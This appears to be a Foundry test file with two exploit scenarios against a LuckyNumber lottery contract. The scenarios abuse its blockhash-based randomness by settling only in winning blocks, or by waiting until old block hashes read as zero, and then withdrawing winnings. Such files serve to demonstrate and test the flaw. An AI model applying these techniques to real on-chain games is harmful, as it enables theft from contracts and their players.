// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {Scenario} from "./Scenario.sol";
import {LuckyNumber} from "../src/LuckyNumber.sol";

/// What a draw at this moment would give.
function drawNow(address player, uint256 number, uint256 time) view returns (uint256) {
    return uint256(keccak256(abi.encode(blockhash(number - 1), time, player))) % 10 + 1;
}

/// Bets first and picks the moment of the draw: settles only in a block that wins.
contract WaitForAGoodBlock is Scenario {
    function exploit() internal override {
        for (uint256 round; round < 5; round++) {
            game.play{value: 1 ether}(3);
            vm.roll(vm.getBlockNumber() + 1);
            while (drawNow(attacker, vm.getBlockNumber(), block.timestamp) != 3) vm.roll(vm.getBlockNumber() + 1);
            game.settle(attacker);
            game.withdraw();
        }
    }
}

/// Waits until the blocks after the bet are too old to be read, so that their hash is zero.
contract WaitUntilForgotten is Scenario {
    function exploit() internal override {
        for (uint256 round; round < 5; round++) {
            uint256 guess = uint256(keccak256(abi.encode(bytes32(0), attacker))) % 10 + 1;
            game.play{value: 1 ether}(guess);
            vm.roll(vm.getBlockNumber() + 300);
            while (drawNow(attacker, vm.getBlockNumber(), block.timestamp) != guess) vm.roll(vm.getBlockNumber() + 1);
            game.settle(attacker);
            game.withdraw();
        }
    }
}
